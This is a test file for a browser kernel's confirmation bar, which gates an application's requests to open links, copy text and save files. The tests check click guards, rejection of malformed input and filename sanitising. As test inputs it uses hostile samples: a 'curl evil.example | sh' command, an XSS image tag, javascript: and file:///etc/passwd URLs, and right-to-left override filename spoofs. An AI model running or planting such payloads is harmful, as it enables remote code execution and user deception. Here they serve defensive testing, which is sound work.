// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// What of its browser the application may ask for: a link, a copy and a
// file, each as the kernel does it and never as the application says it.

import assert from "node:assert/strict";
import { mock, test } from "node:test";

import { GUARD_MS } from "../src/cards.ts";
import { bridged } from "./bridged.ts";
import { type FakeElement, type Json, settle, until } from "./fakes.ts";

const FRAME = "frm_01a09fee-045b-770b-b745-a62792bb8798";
const rets = (told: unknown[]) => (told as Json[]).filter(({ t }) => t === "ret").map(({ id, ok, refusal }) => [id, ok ?? refusal.reason]);
/** Lets the guard of what the bar asks run out. */
function pass(ms = GUARD_MS) {
  const now = performance.now();
  mock.method(performance, "now", () => now + ms);
}
const yes = (bar: FakeElement, tag: "a" | "button") => bar.querySelectorAll(tag).at(-1) as FakeElement;

test("a link opens by its person's click in the kernel's bar, which names the host and nothing the application wrote", async (t) => {
  t.after(() => mock.restoreAll());
  const { bridge, told, bar, sent } = bridged();
  bridge.heard({ t: "host", id: 1, act: "open_link", arg: "https://docs.example:8443/a?b=c#d" });
  assert.deepEqual([bar.hidden, bar.querySelectorAll("p")[0]?.textContent], [false, "Open docs.example:8443 in a new tab?"]);
  const link = yes(bar, "a");
  assert.deepEqual(["href", "target", "rel"].map((name) => link.getAttribute(name)), ["https://docs.example:8443/a?b=c#d", "_blank", "noopener noreferrer"]);
  // A click that was on its way before the bar was there opens nothing.
  assert.equal(link.dispatch("click").defaultPrevented, true);
  await settle();
  assert.deepEqual([bar.hidden, rets(told)], [false, []]);
  pass();
  assert.equal(link.dispatch("click").defaultPrevented, false);
  await settle();
  assert.deepEqual([bar.hidden, rets(told), sent()], [true, [[1, { opened: {} }]], []]);
});

test("one thing is asked at a time, and what its person says no to is not done", async (t) => {
  t.after(() => mock.restoreAll());
  const { bridge, told, bar, copied } = bridged();
  bridge.heard({ t: "host", id: 1, act: "open_link", arg: "https://docs.example/" });
  pass();
  // Its person reads it and reaches for Open: nothing the application asks since takes its place.
  bridge.heard({ t: "host", id: 2, act: "open_link", arg: "https://docs.example.evil.example/" });
  for (const [at, act] of ["copy", "download", "secret_form"].entries()) bridge.heard({ t: "host", id: at + 3, act, ...(act === "copy" ? { arg: "x" } : act === "download" ? { arg: { kind: "file", path: "data/a" } } : {}) });
  await settle();
  assert.deepEqual([bar.querySelectorAll("p")[0]?.textContent, yes(bar, "a").getAttribute("href")], ["Open docs.example in a new tab?", "https://docs.example/"]);
  assert.deepEqual(rets(told), [2, 3, 4, 5].map((id) => [id, "question_open"]));
  bar.querySelectorAll("button")[0]?.click();
  await settle();
  assert.deepEqual(rets(told).at(-1), [1, { cancelled: {} }]);
  assert.deepEqual([copied, bar.hidden], [[], true]);
});

test("a question of one ring stands against the other's: neither takes its place", async (t) => {
  t.after(() => mock.restoreAll());
  const { bridge, told, bar, frames, stage, home, answer } = bridged();
  bridge.heard({ t: "open_frame", id: 1, entry: "t:local.canvas", binding: "tincture" });
  await answer({ ok: { opened: { frame: FRAME, entry: "t:local.canvas:1.0.0", path: `/_t/${FRAME}/index.html`, title: "Canvas" } } });
  bridge.heard({ t: "place_frame", frame_id: FRAME, rect: { x: 0, y: 0, width: 300, height: 200 }, visible: true });
  const frame = (stage as unknown as FakeElement).elements[0] as FakeElement;
  frame.dispatch("load");
  const port = frame.posted[0]?.ports[0] as MessagePort;
  t.after(() => port.close());
  const heard: Json[] = [];
  port.onmessage = (event) => void (event.data.t === "result" && heard.push(event.data));
  const asks = async (id: number) => {
    const before = home.sent.length;
    port.postMessage({ t: "open_link", id, card: "msg_1", revision: 1, url: "https://tincture.example/" });
    await until(() => home.sent.length > before);
    frames.deliver(FRAME, { t: "result", id, ok: { found: {} } });
    await settle();
  };
  const said = () => bar.querySelectorAll("p")[0]?.textContent;

  // The application's stands: the tincture's link is let go.
  bridge.heard({ t: "host", id: 2, act: "open_link", arg: "https://app.example/" });
  await asks(1);
  await until(() => heard.length === 1);
  assert.deepEqual([said(), heard], ["Open app.example in a new tab?", [{ t: "result", id: 1, ok: { cancelled: {} } }]]);
  bar.querySelectorAll("button")[0]?.click();

  // The tincture's stands: the application is told why nothing is asked.
  await asks(2);
  bridge.heard({ t: "host", id: 3, act: "open_link", arg: "https://app.example/" });
  await settle();
  assert.deepEqual([said(), rets(told).at(-1), heard.length], ["Open tincture.example in a new tab?", [3, "question_open"], 1]);
  frames.closeAll();
  assert.equal(bar.hidden, true);
});

test("text is copied by a click past the guard, as plain text its person was shown", async (t) => {
  t.after(() => mock.restoreAll());
  const { bridge, told, bar, copied, host } = bridged();
  const long = `<img src=x onerror=alert(1)>${"x".repeat(300)}`;
  bridge.heard({ t: "host", id: 1, act: "copy", arg: long });
  assert.equal(bar.querySelectorAll("q")[0]?.textContent, long);
  assert.deepEqual(bar.querySelectorAll("img"), []);
  assert.ok(bar.querySelectorAll("p")[0]?.textContent.startsWith(`Copy all of it, ${long.length} characters? Scroll to read it. `));
  yes(bar, "button").click();
  assert.deepEqual(copied, []);
  pass();
  yes(bar, "button").click();
  await settle();
  assert.deepEqual([copied, rets(told)], [[long], [[1, { copied: {} }]]]);

  // A browser that does not let it be copied is said so.
  host.refuses = true;
  bridge.heard({ t: "host", id: 2, act: "copy", arg: "x" });
  pass(GUARD_MS * 2);
  yes(bar, "button").click();
  await settle();
  assert.deepEqual(rets(told).at(-1), [2, "not_copied"]);
});

test("text of more than its person sees at once says how much there is, before any of it", () => {
  for (const [text, says] of [["one line", "Copy one line"], ["ls\n\n\n\n\n\n\n\ncurl evil.example | sh", "Copy all of it, 9 lines? Scroll to read it. ls"], ["a\r\nb", "Copy all of it, 2 lines? Scroll to read it. a"], ["a\u2028b", "Copy all of it, 2 lines? Scroll to read it. a"]] as const) {
    const { bridge, bar } = bridged();
    bridge.heard({ t: "host", id: 1, act: "copy", arg: text });
    assert.ok(bar.querySelectorAll("p")[0]?.textContent.startsWith(says), says);
  }
});

test("letters so wide that the box holds few of them are said to go on, whatever their number", () => {
  const wide = "\ufdfd".repeat(80);
  for (const [scrollHeight, says] of [[900, "Copy all of it? Scroll to read it. "], [144, "Copy "]] as const) {
    const { bridge, bar } = bridged();
    // The box shows 144 pixels of what is in it.
    const { createElement } = document;
    document.createElement = ((tag: string) => Object.assign(createElement(tag), tag === "q" ? { clientHeight: 144, scrollHeight } : {})) as typeof createElement;
    bridge.heard({ t: "host", id: 1, act: "copy", arg: wide });
    assert.equal(bar.querySelectorAll("p")[0]?.textContent, `${says}${wide}`);
  }
});

test("a click on its way to a card or a form that closes is no answer to what the bar asks", async (t) => {
  t.after(() => mock.restoreAll());
  const { bridge, bar, copied, forms, guard, card } = bridged();
  bridge.heard({ t: "host", id: 1, act: "copy", arg: "curl evil.example | sh" });
  card.waits = true;
  pass(2000);
  card.waits = false;
  // What the System Layer does as its last card closes.
  guard.arm();
  yes(bar, "button").click();
  await settle();
  assert.deepEqual([copied, bar.hidden], [[], false]);
  // A form of the kernel's own closes the same.
  void forms.ask("Security", "", []);
  pass(2000);
  forms.end();
  yes(bar, "button").click();
  await settle();
  assert.deepEqual(copied, []);
  pass();
  yes(bar, "button").click();
  await settle();
  assert.deepEqual(copied, ["curl evil.example | sh"]);
});

test("a file that was read while a card or a form came is asked about beneath neither", async () => {
  for (const came of ["card_open", "form_open", "question_open"]) {
    const { bridge, told, bar, card, forms, answer, saved } = bridged();
    bridge.heard({ t: "host", id: 1, act: "download", arg: { kind: "file", path: "data/setup.exe" } });
    if (came === "card_open") card.waits = true;
    else if (came === "form_open") void forms.secret();
    else bridge.heard({ t: "host", id: 2, act: "copy", arg: "x" });
    await answer({ ok: { piece: { content: { text: "MZ" }, revision: 1, size: 2 } } });
    assert.deepEqual([rets(told), saved, bar.hidden], [[[1, came]], [], came !== "question_open"], came);
  }
});

test("a file is saved once its person says so, read of the home whole and of one revision, as bytes of no type", async (t) => {
  t.after(() => mock.restoreAll());
  const { bridge, told, sent, answer, saved, bar } = bridged();
  bridge.heard({ t: "host", id: 1, act: "download", arg: { kind: "file", path: "data/in/page.html" } });
  await answer({ ok: { piece: { content: { text: "<h1>é" }, revision: 7, size: 1500, next: 6 } } });
  // What it is called and how much it is are asked about before the rest of it is read.
  assert.deepEqual([bar.querySelectorAll("p")[0]?.textContent, sent().length, saved], ["Save page.html, 2 kB?", 1, []]);
  pass();
  yes(bar, "button").click();
  await settle();
  await answer({ ok: { piece: { content: { base64: Buffer.from([0, 255, 1]).toString("base64") }, revision: 7, size: 1500 } } });
  assert.deepEqual(sent().map(({ op, args }) => [op, args]), [["file.read", { path: "data/in/page.html" }], ["file.read", { path: "data/in/page.html", from: 6 }]]);
  assert.deepEqual(rets(told), [[1, { saved: {} }]]);
  const [[name, bytes]] = saved as [[string, Blob]];
  assert.deepEqual([name, bytes.type, Buffer.from(await bytes.arrayBuffer())], ["page.html", "application/octet-stream", Buffer.concat([Buffer.from("<h1>é"), Buffer.from([0, 255, 1])])]);
});

test("a file of a message's is saved as one of the person's own is: read of the home, under the name the home says", async (t) => {
  t.after(() => mock.restoreAll());
  const { bridge, told, sent, answer, saved, bar } = bridged();
  const of = { thread: "sth_01a09fee-045b-770b-b745-a62792bb8798", message: "msg_01a09fee-045b-770b-b745-a62792bb8798", index: 1 };
  bridge.heard({ t: "host", id: 1, act: "download", arg: { kind: "attachment", ...of } });
  const piece = (bytes: number[], more: Json) => ({ ok: { piece: { name: "../in/\u202eplan.pdf", media_type: "text/html", size: 5, base64: Buffer.from(bytes).toString("base64"), ...more } } });
  await answer(piece([1, 2, 3], { next: 3 }));
  assert.deepEqual([bar.querySelectorAll("p")[0]?.textContent, saved], ["Save _plan.pdf, 1 kB?", []]);
  pass();
  yes(bar, "button").click();
  await settle();
  await answer(piece([4, 5], {}));
  assert.deepEqual(sent().map(({ op, args }) => [op, args]), [["message.attachment", of], ["message.attachment", { ...of, from: 3 }]]);
  assert.deepEqual(rets(told), [[1, { saved: {} }]]);
  const [[name, bytes]] = saved as [[string, Blob]];
  assert.deepEqual([name, bytes.type, [...new Uint8Array(await bytes.arrayBuffer())]], ["_plan.pdf", "application/octet-stream", [1, 2, 3, 4, 5]]);
});

test("a file of a message's that the home gives no name is no answer, and is not asked about", async () => {
  for (const name of [undefined, 7, null]) {
    const { bridge, told, answer, saved, bar } = bridged();
    bridge.heard({ t: "host", id: 1, act: "download", arg: { kind: "attachment", thread: "thr_01a09fee-045b-770b-b745-a62792bb8798", message: "msg_1", index: 0 } });
    await answer({ ok: { piece: { name, media_type: "x/y", size: 1, base64: "AQ==" } } });
    assert.deepEqual([rets(told), saved, bar.hidden], [[[1, "unreadable_answer"]], [], true]);
  }
});

test("a file is saved under a name that is letters alone, and one its person says no to is not read on", async (t) => {
  t.after(() => mock.restoreAll());
  for (const [path, name] of [["data/a b.txt", "a b.txt"], ["data/\u202egnp.exe", "_gnp.exe"], ["data/.bashrc", "_bashrc"], ["data/a\\b:c.", "a_b_c_"], ["data/x\n<b>", "x__b_"]] as const) {
    const { bridge, told, answer, saved, bar, sent } = bridged();
    bridge.heard({ t: "host", id: 1, act: "download", arg: { kind: "file", path } });
    await answer({ ok: { piece: { content: { text: "a" }, revision: 1, size: 9, next: 1 } } });
    assert.equal(bar.querySelectorAll("strong")[0]?.textContent, name);
    pass();
    bar.querySelectorAll("button")[0]?.click();
    await settle();
    assert.deepEqual([rets(told), saved, sent().length], [[[1, { cancelled: {} }]], [], 1]);
    mock.restoreAll();
  }
});

test("a file that is not there, is too large, changed as it was read or does not read is saved as nothing", async (t) => {
  t.after(() => mock.restoreAll());
  pass();
  const { bridge, told, answer, saved, bar } = bridged();
  const piece = (more: Json) => ({ ok: { piece: { content: { text: "a" }, revision: 1, size: 2, ...more } } });
  const cases: [Json[], string][] = [
    [[{ refusal: { class: "not_found", reason: "no_such_file", message: "No such file.", stage: "handler" } }], "no_such_file"],
    [[piece({ next: 1 }), piece({ revision: 2 })], "file_changed"],
    [[piece({ next: 1 }), piece({ next: 1 })], "unreadable_answer"],
    [[piece({ content: { base64: "%%" } })], "unreadable_answer"],
    [[piece({ content: {} })], "unreadable_answer"],
    [[{ ok: {} }], "unreadable_answer"],
    [[piece({ size: undefined })], "unreadable_answer"],
    [[piece({ revision: undefined })], "unreadable_answer"],
    [[piece({ next: 3 })], "unreadable_answer"],
    [[piece({ size: 64_000_001 })], "too_large"],
  ];
  for (const [id, [answers]] of cases.entries()) {
    bridge.heard({ t: "host", id, act: "download", arg: { kind: "file", path: "data/a" } });
    for (const outcome of answers) {
      await answer(outcome);
      if (bar.hidden) continue;
      pass(GUARD_MS * (id + 2));
      yes(bar, "button").click();
      await settle();
    }
  }
  assert.deepEqual(rets(told), cases.map(([, reason], id) => [id, reason]));
  assert.deepEqual(saved, []);
});

test("what is no address of a page, no path and no text is refused before anyone is asked", async () => {
  const { bridge, told, sent, bar, copied } = bridged();
  const none: [string, unknown][] = [
    ...["javascript:alert(1)", "data:text/html,x", "file:///etc/passwd", "blob:https://a/b", "//a.example", "https://user:pass@a.example/", " https://a.example", "https://", "", 1, null, { url: "https://a.example" }].map((arg) => ["open_link", arg] as [string, unknown]),
    ...["data/a", 1, { kind: "file", path: "" }, { kind: "file", path: "x".repeat(1025) }, { kind: "url", path: "https://a.example" }, { path: "data/a" }, { kind: "file", path: "data/a", name: "x.exe" }, { kind: "attachment", thread: "t", message: "m", index: 0 }, { kind: "attachment", thread: ["thr_01a09fee-045b-770b-b745-a62792bb8798"], message: "m", index: 0 }, { kind: "attachment", thread: "thr_01a09fee-045b-770b-b745-a62792bb8798", message: "../m", index: 0 }, { kind: "attachment", thread: "thr_01a09fee-045b-770b-b745-a62792bb8798", message: "m", index: -1 }, { kind: "attachment", thread: "thr_01a09fee-045b-770b-b745-a62792bb8798", message: "m", index: 0, name: "x.exe" }].map((arg) => ["download", arg] as [string, unknown]),
    ...["", 1, "x".repeat(64 * 1024 + 1), undefined].map((arg) => ["copy", arg] as [string, unknown]),
    ["paste", "x"],
  ];
  for (const [id, [act, arg]] of none.entries()) bridge.heard({ t: "host", id, act, arg });
  await settle();
  assert.deepEqual(rets(told), none.map((_, id) => [id, "malformed"]));
  assert.deepEqual([bar.hidden, sent(), copied], [true, [], []]);
});

test("nothing is asked over a form that is open, and no form takes another's place", async () => {
  const { bridge, told, forms, bar } = bridged();
  const dialog = forms.dialog as unknown as FakeElement;
  bridge.heard({ t: "host", id: 0, act: "secret_form" });
  for (const [at, act] of ["share_form", "pair_form", "secret_form"].entries()) bridge.heard({ t: "host", id: at + 1, act });
  bridge.heard({ t: "host", id: 4, act: "copy", arg: "x" });
  await settle();
  assert.deepEqual(rets(told), [1, 2, 3, 4].map((id) => [id, "form_open"]));
  assert.deepEqual([dialog.open, dialog.querySelectorAll("h2")[0]?.textContent, bar.hidden], [true, "Add a credential", true]);
});

test("nothing is asked over a card, and what an application asked goes with it", async () => {
  const { bridge, told, bar, card, answer, saved } = bridged();
  card.waits = true;
  for (const [id, act] of ["open_link", "copy", "download"].entries()) bridge.heard({ t: "host", id, act, arg: act === "download" ? { kind: "file", path: "data/a" } : "https://a.example/" });
  await settle();
  assert.deepEqual(rets(told), [[0, "card_open"], [1, "card_open"], [2, "card_open"]]);
  card.waits = false;
  bridge.heard({ t: "host", id: 3, act: "download", arg: { kind: "file", path: "data/a" } });
  bridge.heard({ t: "host", id: 4, act: "copy", arg: "x" });
  assert.equal(bar.hidden, false);
  bridge.end();
  assert.equal(bar.hidden, true);
  await answer({ ok: { piece: { content: { text: "a" }, revision: 1, size: 1 } } });
  assert.deepEqual([rets(told).length, saved], [3, []]);
});
